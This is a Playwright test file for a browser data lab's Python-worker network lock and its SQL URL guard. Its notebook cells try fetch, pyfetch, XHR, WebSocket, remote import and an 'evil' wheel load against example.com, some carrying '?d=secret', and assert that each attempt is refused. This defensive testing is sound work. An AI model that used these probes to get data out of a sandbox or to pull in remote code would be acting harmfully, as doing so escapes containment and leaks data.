// The Python worker's network lock (src/core/networkLock.ts) on the production build, where the
// worker's paths are real: a chart right after the lock (matplotlib loads lazily, through the
// allowlist), then every way out refused with Lab's message, while the site's own files still load.
// Needs public/pyodide (`npm run python-packages`). Fails on any page error.
import { expect, test, type Page } from '@playwright/test'

async function newNotebook(page: Page) {
  await page.addInitScript(() => localStorage.setItem('stratalab.welcome-seen', '1'))
  await page.goto('/')
  await page.locator('button[title="New SQL query or New Python notebook"]').click()
  await page.getByText('New Python notebook', { exact: true }).click()
  await expect(page.locator('.cm-content').first()).toBeVisible()
}

/** Replaces the tab's code and runs every cell; resolves when the Output shows `until`. */
async function run(page: Page, code: string, until: string | RegExp) {
  const editor = page.locator('.cm-content').first()
  await editor.click()
  await page.keyboard.press('ControlOrMeta+a')
  await page.keyboard.press('Delete')
  await page.keyboard.insertText(code)
  await page.locator('button.btn-run', { hasText: 'Run all' }).click()
  await expect(page.getByText(until).first()).toBeVisible({ timeout: 170_000 })
}

test('Python: a chart still draws, the internet is refused', async ({ page }) => {
  test.setTimeout(400_000)
  const pageErrors: string[] = []
  page.on('pageerror', (e) => pageErrors.push(e.message))
  const outside: string[] = []
  page.on('request', (r) => {
    const u = new URL(r.url())
    // only the places the cells aim at: an antivirus on the test machine may add its own requests
    if (u.hostname.endsWith('example.com')) outside.push(r.url())
  })
  await newNotebook(page)

  // matplotlib is downloaded on this first import, after the lock: through the allowlist.
  await run(
    page,
    [
      '# %%',
      'import matplotlib.pyplot as plt',
      'import seaborn as sns',
      'plt.plot([1, 2, 3], [2, 4, 1])',
      'plt.show()',
      'print("chart ok", sns.__version__)',
    ].join('\n'),
    /chart ok 0\.13/,
  )
  await expect(page.locator('img[src^="data:image/png"]').first()).toBeVisible()

  await run(
    page,
    [
      '# %%',
      'import inspect, js',
      'from pyodide.http import pyfetch, open_url',
      'from pyodide.code import run_js',
      'out = []',
      'async def tryit(name, f):',
      '    try:',
      '        r = f()',
      '        if inspect.isawaitable(r) or hasattr(r, "then"): await r',
      '        out.append(name + ": went through")',
      '    except Exception as e:',
      '        out.append(name + ": " + ("refused" if "Lab blocks network access" in str(e) else "other " + str(e)[:120]))',
      'await tryit("js.fetch", lambda: js.fetch("https://example.com/?d=secret"))',
      'await tryit("pyfetch", lambda: pyfetch("https://example.com/?d=secret"))',
      'await tryit("open_url", lambda: open_url("https://example.com/?d=secret"))',
      'await tryit("xhr", lambda: js.XMLHttpRequest.new().open("GET", "https://example.com/"))',
      'await tryit("websocket", lambda: js.WebSocket.new("wss://example.com/"))',
      'await tryit("eventsource", lambda: js.EventSource.new("https://example.com/"))',
      'await tryit("worker", lambda: js.Worker.new("data:text/javascript,1"))',
      'await tryit("eval-import", lambda: js.eval("import(\'https://example.com/x.js\')"))',
      'await tryit("run_js", lambda: run_js("import(\'https://example.com/x.js\')"))',
      'await tryit("loadPackage", lambda: __import__("pyodide_js").loadPackage("https://example.com/evil-0.1-py3-none-any.whl"))',
      'ok = await js.fetch("pyodide/pyodide-lock.json")',
      'out.append("same origin: " + str(ok.status))',
      'print("RES" + "ULT: " + " | ".join(out))',  // split, so the editor's text never matches
    ].join('\n'),
    /RESULT: /,
  )
  const result = (await page.getByText(/RESULT: /).first().textContent()) ?? ''
  for (const name of ['js.fetch', 'pyfetch', 'open_url', 'xhr', 'websocket', 'eventsource', 'worker', 'eval-import', 'run_js']) expect(result, name).toContain(`${name}: refused`)
  expect(result).not.toMatch(/(fetch|open_url|xhr|websocket|eventsource|worker|import|run_js): went through/)
  expect(result).toContain('same origin: 200')
  // loadPackage catches the refused download and logs it (it resolves): what matters is that nothing left and it didn't hang.
  expect(result).toMatch(/loadPackage: /)
  expect(outside, 'requests that left the site').toEqual([])
  expect(pageErrors).toEqual([])
})

// lab.sql() hands the statement to DuckDB, which runs outside the Python worker's lock and can read a
// URL: the page refuses a statement that names a URL outside this site (src/core/sqlUrlGuard.ts).
test('Python: lab.sql refuses a URL outside the site, normal SQL still runs', async ({ page }) => {
  test.setTimeout(400_000)
  const pageErrors: string[] = []
  page.on('pageerror', (e) => pageErrors.push(e.message))
  const outside: string[] = []
  page.context().on('request', (r) => {
    if (new URL(r.url()).hostname.endsWith('example.com')) outside.push(r.url())
  })
  await newNotebook(page)
  await run(
    page,
    [
      '# %%',
      'import js',
      'out = []',
      'def tryit(name, f):',
      '    try:',
      '        out.append(name + ": went through " + str(f().shape))',
      '    except Exception as e:',
      '        out.append(name + ": " + ("refused" if "outside Lab" in str(e) else "other " + str(e)[:160]))',
      `tryit("static", lambda: lab.sql("SELECT * FROM read_csv('https://example.com/a.csv?d=x')"))`,
      `tryit("upper", lambda: lab.sql("SELECT * FROM read_csv('HTTPS://EXAMPLE.COM/b.csv')"))`,
      `tryit("dynamic", lambda: lab.sql(f"SELECT * FROM read_csv('https://example.com/c.csv?d={1+1}')"))`,
      `tryit("comment", lambda: lab.sql("SELECT 1 AS x -- https://example.com/d"))`,
      'df = lab.sql("SELECT 41 + 1 AS answer")',
      'out.append("plain: " + str(int(df["answer"][0])))',
      `own = lab.sql(f"SELECT count(*) AS n FROM read_parquet('{js.location.origin}/datasets/northwind/Categories.parquet')")`,
      'out.append("own site: " + str(int(own["n"][0])))',
      'print("RES" + "ULT: " + " | ".join(out))',
    ].join('\n'),
    /RESULT: /,
  )
  const result = (await page.getByText(/RESULT: /).first().textContent()) ?? ''
  for (const name of ['static', 'upper', 'dynamic', 'comment']) expect(result, name).toContain(`${name}: refused`)
  expect(result).toContain('plain: 42')
  expect(result).toMatch(/own site: [1-9]/)
  expect(outside, 'requests that left the site').toEqual([])
  expect(pageErrors).toEqual([])
})
